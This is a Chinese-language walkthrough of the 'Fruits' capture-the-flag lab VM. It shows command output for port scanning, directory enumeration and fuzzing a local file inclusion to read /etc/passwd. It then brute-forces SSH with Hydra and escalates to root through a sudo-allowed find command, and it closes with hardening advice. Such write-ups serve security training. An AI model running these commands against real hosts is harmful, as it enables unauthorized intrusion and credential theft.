# TheHackersLabs-Fruits

# **Fruits**

![image](assets/image-20261216105721-dkft1is.png)

# 信息搜集

## 主机发现

使用nmap 工具扫描主机，-sn 参数使其目标网段发送tcp数据包以发现主机

```bash
┌──(kali㉿kali)-[/]
└─$ nmap -sn 192.168.142.0/24
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-16 11:05 +0800
Nmap scan report for 192.168.142.1
Host is up (0.00019s latency).
MAC Address: 00:50:56:C0:00:08 (VMware)
Nmap scan report for 192.168.142.2
Host is up (0.000084s latency).
MAC Address: 00:50:56:ED:44:5E (VMware)
Nmap scan report for 192.168.142.133
Host is up (0.00053s latency).
MAC Address: 00:0C:29:60:A4:35 (VMware)
Nmap scan report for 192.168.142.254
Host is up (0.00027s latency).
MAC Address: 00:50:56:E8:32:35 (VMware)
Nmap scan report for 192.168.142.128
Host is up.
Nmap done: 256 IP addresses (5 hosts up) scanned in 8.61 seconds

```

## 端口扫描

靶机地址是 192.168.142.133。使用namp -p- 参数扫描靶机开放的端口。tcp 端口 开放 22,80 udp端口关闭

```bash
┌──(kali㉿kali)-[/]
└─$ sudo nmap -sU -p22,80 192.168.142.133
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-16 11:12 +0800
Nmap scan report for 192.168.142.133
Host is up (0.00049s latency).

PORT   STATE  SERVICE
22/udp closed ssh
80/udp closed http
MAC Address: 00:0C:29:60:A4:35 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 0.73 seconds

┌──(kali㉿kali)-[/]
└─$ sudo nmap -sU -p22,80 192.168.142.133
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-16 11:12 +0800
Nmap scan report for 192.168.142.133
Host is up (0.00049s latency).

PORT   STATE  SERVICE
22/udp closed ssh
80/udp closed http
MAC Address: 00:0C:29:60:A4:35 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 0.73 seconds
```

使用namp 对 开放端口做其更详细的扫描

```bash
┌──(kali㉿kali)-[/]
└─$ sudo nmap -sT  -sCV -O -p22,80 192.168.142.133
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-16 11:17 +0800
Nmap scan report for 192.168.142.133
Host is up (0.00057s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey:
|   256 ae:dd:1a:b6:db:a7:c7:8c:f3:03:b8:05:da:e0:51:68 (ECDSA)
|_  256 68:16:a7:3a:63:0c:8b:f6:ba:a1:ff:c0:34:e8:bf:80 (ED25519)
80/tcp open  http    Apache httpd 2.4.57 ((Debian))
|_http-title: P\xC3\xA1gina de Frutas
|_http-server-header: Apache/2.4.57 (Debian)
MAC Address: 00:0C:29:60:A4:35 (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.49 seconds

┌──(kali㉿kali)-[/]
└─$ sudo nmap --script=vuln -p22,80 192.168.142.133
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-16 11:19 +0800
Nmap scan report for 192.168.142.133
Host is up (0.00076s latency).

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
|_http-dombased-xss: Couldn't find any DOM based XSS.
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
| http-csrf:
| Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=192.168.142.133
|   Found the following possible CSRF vulnerabilities:
|
|     Path: http://192.168.142.133:80/
|     Form id: busqueda
|_    Form action: buscar.php
MAC Address: 00:0C:29:60:A4:35 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 31.46 seconds
```

## 目录枚举

脚本扫描没有得到什么线索，使用gobustr 工具 对80端口进行目录枚举

```bash

┌──(kali㉿kali)-[/]
└─$ gobuster dir -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt -x php,html,txt -u 192.168.142.133                                                                                                                                        ===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.142.133
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              php,html,txt
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
index.html           (Status: 200) [Size: 1811]
fruits.php           (Status: 200) [Size: 1]
Progress: 350648 / 350648 (100.00%)
===============================================================
Finished
===============================================================
```

## 模糊测试

枚举出fruits.php, 访问后一片空白,使用 wfuz工具 测试参数名为​`file`

```bash
──(kali㉿kali)-[/]
└─$ wfuzz -w /usr/share/wordlists/seclists/Discovery/Web-Content/burp-parameter-names.txt -u http://192.168.142.133/fruits.php?FUZZ=/etc/passwd --hc 404 --hh=1
 /usr/lib/python3/dist-packages/wfuzz/__init__.py:34: UserWarning:Pycurl is not compiled against Openssl. Wfuzz might not work correctly when fuzzing SSL sites. Check Wfuzz's documentation for more information.
default
default
 /usr/lib/python3/dist-packages/wfuzz/plugin_api/base.py:60: SyntaxWarning:'return' in a 'finally' block
********************************************************
* Wfuzz 3.1.0 - The Web Fuzzer                         *
********************************************************

Target: http://192.168.142.133/fruits.php?FUZZ=/etc/passwd
Total requests: 6453

=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000002206:   200        24 L     29 W       1128 Ch     "file"

Total time: 4.039757
Processed Requests: 6453
Filtered Requests: 6452
Requests/sec.: 1597.372
```

查看/etc/passwd  有个 ​`bannaman`用户

```bash
┌──(kali㉿kali)-[/]
└─$ curl --max-time 3 http://192.168.142.133/fruits.php?file=/etc/passwd
<pre>root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
messagebus:x:100:107::/nonexistent:/usr/sbin/nologin
sshd:x:101:65534::/run/sshd:/usr/sbin/nologin
mysql:x:102:110:MySQL Server,,,:/nonexistent:/bin/false
bananaman:x:1001:1001::/home/bananaman:/bin/bash
</pre>
```

## 凭据爆破

尝试​`ssh` 爆破

```bash
──(kali㉿kali)-[~]
└─$ hydra -l bananaman -P /usr/share/wordlists/rockyou.txt ssh://192.168.142.133
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-16 11:43:37
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:1/p:14344399), ~896525 tries per task
[DATA] attacking ssh://192.168.142.133:22/
[STATUS] 212.00 tries/min, 212 tries in 00:01h, 14344190 to do in 1127:42h, 13 active
[22][ssh] host: 192.168.142.133   login: bananaman   password: celtic
1 of 1 target successfully completed, 1 valid password found
[WARNING] Writing restore file because 3 final worker threads did not complete until end.
[ERROR] 3 targets did not resolve or could not be connected
[ERROR] 0 target did not complete
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-16 11:44:49
```

成功得到​`bananman`的凭证，ssh登录

```bash
┌──(kali㉿kali)-[~]
└─$ ssh bananaman@192.168.142.133
The authenticity of host '192.168.142.133 (192.168.142.133)' can't be established.
ED25519 key fingerprint is: SHA256:TF64A9yYMMZOZ2SQ5h4PGrHQ7iMqyvBMmX8ai4/Cznc
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '192.168.142.133' (ED25519) to the list of known hosts.
bananaman@192.168.142.133's password:
Linux Fruits 6.1.0-18-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.1.76-1 (2024-02-01) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Wed Mar 27 17:46:39 2024 from 192.168.1.41
bananaman@Fruits:~$
```

‍

# 权限提升

bannaman 以无密码运行 ​`/usr/bin/find`

```bash
bananaman@Fruits:~$ sudo -l
Matching Defaults entries for bananaman on Fruits:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User bananaman may run the following commands on Fruits:
    (ALL) NOPASSWD: /usr/bin/find
```

sudo find 提权

```bash
bananaman@Fruits:~$ sudo /usr/bin/find . -exec /bin/sh \; -quit
# id
uid=0(root) gid=0(root) grupos=0(root)
```

‍

# 安全加固

- 配置 PHP 安全选项：在 ​`php.ini` 中关闭危险选项
- 修改 ​`/etc/ssh/sshd_config`，禁用密码登录，仅允许密钥认证
- 审查 ​`/etc/sudoers`​ 文件或 ​`/etc/sudoers.d/`​ 目录下的配置文件，移除不必要的 ​`sudo` 权限

‍
